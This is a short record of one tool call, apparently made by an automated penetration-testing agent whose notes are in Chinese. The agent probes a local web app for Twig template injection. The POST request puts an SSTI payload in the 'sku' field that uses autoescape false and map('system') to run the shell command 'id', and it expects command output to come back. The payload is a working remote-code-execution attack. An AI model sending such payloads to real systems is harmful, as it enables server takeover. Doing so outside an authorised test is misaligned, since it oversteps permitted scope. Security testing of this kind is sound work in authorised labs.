# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试raw filter与autoescape false标签绕过Twig转义

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察/sku_system.php是否回显命令执行结果或payload未被转义","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"sku={% autoescape false %}{{['id']|map('system')|join}}{% endautoescape %}\u0026name=ssti_autoescape_test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"},"human_readable_thought":"测试raw filter与autoescape false标签绕过Twig转义","identifier":"twig_raw_autoescape_bypass_test","next_movements":[{"id":"twig_raw_filter_test","op":"doing"}]}
```

